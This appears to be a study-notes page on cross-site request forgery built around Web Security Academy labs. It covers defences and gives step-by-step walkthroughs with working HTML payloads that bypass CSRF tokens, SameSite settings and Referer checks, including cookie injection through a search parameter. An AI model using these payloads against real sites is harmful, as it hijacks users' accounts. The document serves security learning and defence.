[Home](../README.md) / [All topics](README.md) / Browser attacks

# Cross-site request forgery (CSRF)

> **In plain words:** Another website makes your browser do something on a site where you are logged in.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Lab: no defences](#lab-no-defences) · [How the attack is delivered](#how-the-attack-is-delivered) · [Common defences](#common-defences) · [Bypassing CSRF tokens](#bypassing-csrf-tokens) · [SameSite cookies](#samesite-cookies) · [Bypassing Referer checks](#bypassing-referer-checks) · [Mitigation](#mitigation)

## What it is

The browser adds cookies to requests automatically. In a CSRF attack, a malicious page makes the victim's browser send a request to a site where they are logged in, so the site believes the victim asked for it.

## Impact

- Actions performed as the victim
- Changed email address, password or profile
- Unwanted payments or purchases
- Changed or deleted data
- Misuse of the victim's permissions
- Loss of trust
- Compliance and financial problems

## Lab: no defences

1. Log in and change your email address.
2. Find the request in Burp. Right-click and choose **Engagement tools > Generate CSRF PoC**.
3. Change the email address in the PoC.
4. Put it on the exploit server and deliver it:

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="anything@web-security-academy.net">
</form>
<script>document.forms[0].submit();</script>
```

## How the attack is delivered

- A link in an email or message that leads to the attacker's page
- Content placed on a popular site, such as in a comment

## Common defences

| Defence | How it works |
|---|---|
| CSRF token | A secret, unpredictable value that must be sent with each sensitive request |
| SameSite cookies | The browser limits when cookies go with requests from other sites |
| Referer check | The app checks which page sent the request. Weaker than a token |

## Bypassing CSRF tokens

A token normally travels as a hidden form field:

```http
POST /my-account/change-email HTTP/1.1
Host: normal-website.com
Content-Type: application/x-www-form-urlencoded

csrf=EXAMPLE-TOKEN&email=example@normal-website.com
```

### 1. The check depends on the method

The token is checked for `POST` but not for `GET`.

1. Send the email change request to Repeater.
2. Choose **Change request method**.
3. Generate a CSRF PoC from the `GET` request and deliver it.

### 2. The check runs only if a token is present

1. Change the token. The request fails.
2. Remove the whole `csrf` parameter, not just its value. The request works.
3. Generate a PoC without the token and deliver it.

### 3. The token is not tied to the session

The app accepts any token it has issued.

1. Log in as `carlos`, start an email change, copy the token and drop the request.
2. Log in as `wiener`, start an email change and replace the token with the copied one. It works.
3. Get a fresh token from your own account and put it in the PoC:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="FRESH-UNUSED-TOKEN">
</form>
<script>document.forms[0].submit();</script>
```

### 4. The token is tied to a different cookie

The token matches a `csrfKey` cookie, but that cookie is not linked to the session. The attacker needs a way to set a cookie in the victim's browser.

1. From your own account, copy the `csrfKey` cookie and the `csrf` token.
2. Use both in the other account's request. It works.
3. The search feature puts your text in a `Set-Cookie` header. Use it to plant your cookie:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="YOUR-TOKEN">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20SameSite=None" onerror="document.forms[0].submit()">
```

### 5. The token is only copied into a cookie

This is the "double submit" method. The app only checks that the cookie and the parameter match, so any made-up value works.

1. Change both values to the same text. The request is accepted.
2. Use the search feature to plant a fake cookie:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="fake">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();">
```

## SameSite cookies

SameSite decides whether a cookie goes with a request that starts on another site. Chrome has used `Lax` by default since 2021.

### Site and origin

| Term | Includes | Example |
|---|---|---|
| Site | Scheme, main domain and one level before it | `https://` and `example.com`, including its subdomains |
| Origin | Exact scheme, host name and port | `https://app.example.com:443` |

`http://app.example.com` and `https://app.example.com` count as different sites in most browsers.

### The three levels

| Level | When the cookie is sent from another site |
|---|---|
| `Strict` | Never |
| `Lax` | Only for `GET` requests when the user opens the page, such as by clicking a link |
| `None` | Always. Also needs `Secure` |

```http
Set-Cookie: session=EXAMPLE; SameSite=Strict
Set-Cookie: trackingId=EXAMPLE; SameSite=None; Secure
```

- `Strict` is the safest, but links from other sites open the page logged out.
- `None` suits cookies made for use on other sites, such as tracking cookies.
- A session cookie with `None` is worth investigating.

### Bypass Lax with a GET request

Some frameworks let a parameter such as `_method` override the real method.

1. Log in and change your email address. The request has no unpredictable token.
2. Check the login response. No SameSite value is set, so the browser uses `Lax`.
3. In Repeater, change the request to `GET`. The server allows only `POST`.
4. Add `&_method=POST`. The server accepts it:

```http
GET /my-account/change-email?email=foo%40web-security-academy.net&_method=POST HTTP/1.1
```

5. Deliver a page that opens this address:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned@web-security-academy.net&_method=POST";
</script>
```

### Bypass Strict with an on-site redirect

If JavaScript on the site redirects the user, the second request comes from the site itself and includes the cookies.

1. Confirm that the email change has no token and works with `GET`.
2. Post a comment. The confirmation page redirects you using `postId`.
3. Change `postId` so the redirect goes to the email change:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```

4. Deliver it to the victim.

This does not work with server-side redirects, because the browser remembers that the request began on another site.

### Topics still to write

*My notes have only headings for these:*

- Bypassing SameSite through vulnerable sibling domains
- Bypassing SameSite Lax with newly issued cookies

## Bypassing Referer checks

The `Referer` header holds the address of the page that sent the request. The name is a historic misspelling. Pages can hide or change it, so it is a weak defence.

### The check runs only if the header is present

1. Change the `Referer`. The request fails with a 400 error.
2. Remove the header completely. The request works.
3. Add this line to the PoC so the browser sends no Referer:

```html
<meta name="referrer" content="no-referrer">
```

### The check can be fooled

| Weak check | Bypass |
|---|---|
| Starts with the site name | `http://vulnerable-website.com.attacker-website.com/csrf-attack` |
| Contains the site name | `http://attacker-website.com/csrf-attack?vulnerable-website.com` |

1. In Repeater, confirm that this is accepted:

```http
Referer: https://arbitrary-incorrect-domain.net?YOUR-LAB-ID.web-security-academy.net
```

2. In the PoC, place the site name in the address:

```javascript
history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net")
```

3. On the exploit server, add this header so the full address is sent:

```http
Referrer-Policy: unsafe-url
```

4. Deliver the page.

## Mitigation

- Use a CSRF token that is unpredictable, tied to the session and checked on every sensitive request.
- Set `SameSite=Lax` or `Strict` on session cookies.
- Never change data with `GET` requests.
- Ask for the password again before sensitive changes.

---

Previous: [Dangling markup injection](22-dangling-markup.md) | Next: [Clickjacking](24-clickjacking.md)
